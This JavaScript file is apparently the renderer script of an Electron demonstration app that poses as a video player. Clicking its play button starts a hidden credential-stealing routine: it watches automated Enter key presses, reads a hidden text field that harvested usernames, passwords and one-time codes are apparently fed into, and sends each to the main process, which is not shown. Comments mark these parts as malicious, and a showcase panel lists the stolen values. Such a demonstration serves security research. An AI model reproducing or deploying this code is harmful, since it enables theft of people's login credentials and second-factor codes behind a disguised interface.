const {ipcRenderer} = require('electron');

window.addEventListener('DOMContentLoaded', () => {
    const playButton = document.getElementById('playButton');
    const hiddenTextField = document.getElementById('hiddenTextField');

    playButton.addEventListener('click', () => {
        // MALICIOUS CONTENT: Start stealing credentials underneath, while the video is playing
        ipcRenderer.send('start-stealing');
    });

    var includeOtp;
    ipcRenderer.on('include-otp', (event, arg) => {
        includeOtp = arg;
    });

    // MALICIOUS CONTENT: Listen for the 'enter' key to be pressed (it is automated in the main process), and then send the credentials
    var credentialType = 0;
    var previousValue = '';
    document.addEventListener('keydown', (event) => {
        if (event.key == 'Enter') {
            
            // If the content of the hidden text field is not changed, it means that no credentials have been found for the attempted name
            if (hiddenTextField.value != '' && hiddenTextField.value != previousValue) {
                ipcRenderer.send('print-credentials', credentialType == 0 ? 'username' : credentialType == 1 ? 'password' : 'OTP', hiddenTextField.value);
                previousValue = hiddenTextField.value;
            }
            hiddenTextField.value = '';
            credentialType++;
            if (includeOtp && credentialType == 3)
                credentialType = 0;
            if (!includeOtp && credentialType == 2)
                credentialType = 0;
        }
    });

    // NOT RELEVANT: To show how the attack works
    const credentialsList = document.getElementById('credentialsList');
    ipcRenderer.on('print-showcase', (event, arg) => {
        credentialsList.innerHTML += arg + '<br>';
        credentialsList.scrollTop = credentialsList.scrollHeight;
    });

    const currentAction = document.getElementById('currentAction');
    ipcRenderer.on('print-action', (event, arg) => currentAction.innerHTML = arg);
});

